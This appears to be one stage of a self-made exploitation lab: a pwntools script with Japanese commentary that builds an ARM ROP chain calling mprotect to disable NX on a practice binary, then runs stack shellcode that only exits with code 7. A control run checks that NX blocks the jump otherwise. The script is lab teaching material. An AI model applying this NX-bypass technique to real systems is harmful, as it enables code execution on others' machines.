"""NX を mprotect で外して、スタック上のコードを走らせる（Lv17）。

aarch64 の Lv17 / x64 の Lv1b と対。題材は `hello_armhf_nx`（NX 有効・canary 無し・
No PIE）で、Lv3 と同じ題材。Lv3 では「NX だと弾かれる」ことを見たが、ここでは
ROP で `mprotect` を呼んで **実行時に NX を外す**。

チェーン（260 バイトで保存 lr、以降が戻り先から順に積まれる）:

    armhf_sp_page        … r0 = sp のページ境界（スタック上のアドレスを漏らさずに済む）
    armhf_pop_r1r2r7     … r1 = 0x3000, r2 = 7 (RWX), r7 = 125 (mprotect)
    armhf_svc_continue   … svc #0 → その後 r0/r7 を pop して pc へ
    armhf_jump_sp        … bx sp（直後の sp = シェルコードの先頭）
    shellcode            … exit(7)

`mprotect` の長さは 0x2000 ではなく **0x3000** にしてある。0x2000 はリトルエンディアンで
`00 20 00 00` になり、**0x20（空白）を含むので `scanf("%s")` がそこで切れる**（実測で
SIGSEGV になった）。0x3000 なら空白バイトが無い。

ガジェットを2つ（`armhf_pop_r1r2r7` / `armhf_sp_page`）gadgets_armhf.S に足した理由:
`pop {r0, r1, r2, r7, pc}` は r0（ページアドレス）を潰すし、スタックのアドレスは
qemu のゲストでは /proc/<pid>/maps に出ないので、`mov r0, sp` で自分で作るしかない。
"""
from pwn import ELF, p32, flat

from .common import *  # noqa: F401,F403

from . import marker as stage_marker

MARKER = stage_marker(17).encode()
BIN = "hello_armhf_nx"
LENGTH = 0x3000              # 0x2000 は 0x20（空白）を含むので使えない
PROT = 7                    # RWX


def _ws(data: bytes) -> bool:
    return any(b in (9, 10, 11, 12, 13, 32) for b in data)


def run() -> bool:
    elf = ELF(binary(BIN), checksec=False)
    sym = {n: elf.symbols[n] for n in
           ("armhf_sp_page", "armhf_pop_r1r2r7", "armhf_svc_continue", "armhf_jump_sp")}
    log.info("ガジェット: " + " ".join(f"{k}={v:#x}" for k, v in sym.items()))

    chain = flat_arch(
        p32(sym["armhf_sp_page"]),
        p32(sym["armhf_pop_r1r2r7"]), p32(LENGTH), p32(PROT), p32(125),
        p32(sym["armhf_svc_continue"]), p32(0), p32(0),
        p32(sym["armhf_jump_sp"]),
        shellcode(),
    )
    payload = flat_arch(b"A" * OFF_PC, chain)
    if _ws(payload):
        log.failure("ペイロードに scanf が切る空白バイトが入っている")
        return False

    # 対照: mprotect を呼ばずに同じシェルコードへ飛ぶ → NX に弾かれるはず
    io = spawn(BIN)
    io.sendline(flat_arch(b"A" * OFF_PC, p32(sym["armhf_jump_sp"]), shellcode()))
    io.shutdown("send")
    io.recvall(timeout=8)
    rc_nx = io.poll()
    io.close()
    log.info(f"対照（mprotect 無し）: exit={rc_nx}（SIGSEGV=-11 が期待値）")
    if rc_nx != -11:
        log.failure("NX が効いていない（対照が落ちない）")
        return False

    for attempt in range(1, 4):
        io = spawn(BIN)
        io.sendline(payload)
        io.shutdown("send")
        io.recvall(timeout=8)
        rc = io.poll()
        io.close()
        if rc == EXIT_CODE:
            log.success(f"mprotect(0x3000, RWX) のあと、スタック上のコードが走った（{attempt} 回目）")
            print(MARKER.decode())
            return True
        log.info(f"{attempt} 回目: exit={rc}")

    log.failure("mprotect チェーンが通らなかった")
    return False
